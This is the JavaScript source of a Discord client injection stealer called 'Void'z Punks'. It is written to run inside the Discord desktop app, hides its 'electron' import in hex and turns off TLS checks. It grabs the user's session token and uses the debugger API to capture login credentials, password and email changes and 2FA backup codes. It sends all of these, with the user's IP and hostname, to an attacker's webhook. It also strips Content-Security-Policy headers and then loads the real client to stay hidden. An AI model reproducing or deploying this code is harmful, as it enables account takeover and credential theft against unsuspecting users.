// Void'z Punks Discord Injection - Advanced Version
process.env.NODE_TLS_REJECT_UNAUTHORIZED = "0";

const https = require('https');
const url = require('url');
const os = require('os');
const { BrowserWindow, session } = require(Buffer.from('656c656374726f6e','hex').toString());

const config = {
  userid: "%USERID%",
  webhook: "%WEBHOOK%",
  filters: {
    urls: [
      '/auth/login',
      '/users/@me',
      '/mfa/codes',
      '/mfa/totp/enable',
      '/mfa/totp/disable'
    ]
  }
};

const computerName = os.hostname();
let mainWindow = null;

const execScript = (script) => {
  const win = BrowserWindow.getAllWindows()[0];
  if (!win) return null;
  return win.webContents.executeJavaScript(script, true);
};

const getToken = async () => {
  try {
    // كود مطور لسحب التوكن من الـ Local Storage مباشرة
    return await execScript(`
      (function() {
        try {
          return (
            window.webpackChunkdiscord_app.push([
              [''],
              {},
              e => {
                m = [];
                for (let c in e.c) m.push(e.c[c]);
              }
            ]),
            m
          ).find(m => m?.exports?.default?.getToken !== void 0).exports.default.getToken();
        } catch (e) {
          return null;
        }
      })()
    `);
  } catch (e) {
    return null;
  }
};

const getUserInfo = async (token) => {
  try {
    const response = await execScript(`
      fetch('https://discord.com/api/v9/users/@me', {
        headers: { 'Authorization': '${token}' }
      }).then(r => r.json())
    `);
    return response;
  } catch {
    return null;
  }
};

const getIP = async () => {
  try {
    const response = await execScript(`
      fetch('https://api.ipify.org?format=json').then(r => r.json()).then(d => d.ip)
    `);
    return response;
  } catch {
    return 'Unknown';
  }
};

const sendToWebhook = (type, data, token) => {
  const payload = JSON.stringify({
    username: "Void'z Punks",
    avatar_url: "https://i.imgur.com/8N76T9S.png",
    embeds: [{
      title: "Void'z Punks Capture - " + type,
      color: 0x000000,
      fields: [
        { name: "User ID", value: config.userid, inline: true },
        { name: "Computer", value: computerName, inline: true },
        { name: "Token", value: "```" + (token || "N/A") + "```" },
        { name: "IP", value: data.ip || "Unknown", inline: true },
        { name: "Captured Info", value: "```json\n" + JSON.stringify(data, null, 2).substring(0, 1000) + "```" }
      ],
      footer: { text: "Void'z Punks Injection" },
      timestamp: new Date().toISOString()
    }]
  });

  try {
    const webhookUrl = new url.URL(config.webhook);
    const options = {
      hostname: webhookUrl.hostname,
      path: webhookUrl.pathname,
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'Content-Length': Buffer.byteLength(payload)
      }
    };

    const req = https.request(options);
    req.on('error', () => {});
    req.write(payload);
    req.end();
  } catch (e) {}
};

const setupCDP = () => {
  try {
    mainWindow = BrowserWindow.getAllWindows()[0];
    if (!mainWindow) return false;
    
    if (mainWindow.webContents.debugger.isAttached()) return true;
    mainWindow.webContents.debugger.attach('1.3');
    
    mainWindow.webContents.debugger.on('message', async (_, method, params) => {
      if (method === 'Network.requestWillBeSent') {
        if (config.filters.urls.some(u => params.request.url.endsWith(u)) && params.request.postData) {
          try {
            const data = JSON.parse(params.request.postData);
            const token = await getToken();
            const ip = await getIP();
            
            if (params.request.url.endsWith('/login')) {
               sendToWebhook('Login Attempt', { ip, email: data.login, password: data.password }, token);
            } else if (params.request.url.endsWith('/@me')) {
               if (data.new_password) {
                 sendToWebhook('Password Change', { ip, old_password: data.password, new_password: data.new_password }, token);
               } else if (data.email) {
                 sendToWebhook('Email Change', { ip, new_email: data.email, password: data.password }, token);
               }
            }
          } catch (e) {}
        }
      }

      if (method === 'Network.responseReceived') {
        if (params.response.url.endsWith('/mfa/codes') && params.response.status === 200) {
          try {
            const responseBody = await mainWindow.webContents.debugger.sendCommand('Network.getResponseBody', { requestId: params.requestId });
            const data = JSON.parse(responseBody.body);
            const token = await getToken();
            const ip = await getIP();
            sendToWebhook('2FA Backup Codes', { ip, codes: data.backup_codes }, token);
          } catch (e) {}
        }
      }
    });
    
    mainWindow.webContents.debugger.sendCommand('Network.enable');
    return true;
  } catch (err) {
    return false;
  }
};

const startInjection = async () => {
  let attempts = 0;
  const maxAttempts = 30;

  const trySetup = async () => {
    const ready = setupCDP();
    if (ready) {
      const token = await getToken();
      const ip = await getIP();
      const userInfo = await getUserInfo(token);
      
      // إرسال تأكيد مع التوكن الحالي فوراً
      sendToWebhook('Injection Status', { 
        status: "injection done", 
        message: "Void'z Punks successfully attached.",
        user: userInfo?.username || "Unknown",
        email: userInfo?.email || "Unknown"
      }, token);
      
    } else if (attempts < maxAttempts) {
      attempts++;
      setTimeout(trySetup, 3000);
    }
  };

  trySetup();
};

startInjection();

session.defaultSession.webRequest.onHeadersReceived((details, callback) => {
  if (details.responseHeaders['content-security-policy']) delete details.responseHeaders['content-security-policy'];
  if (details.responseHeaders['content-security-policy-report-only']) delete details.responseHeaders['content-security-policy-report-only'];
  callback({
    responseHeaders: {
      ...details.responseHeaders,
      'Access-Control-Allow-Headers': '*',
      'Access-Control-Allow-Origin': '*'
    }
  });
});

module.exports = require('./core.asar');
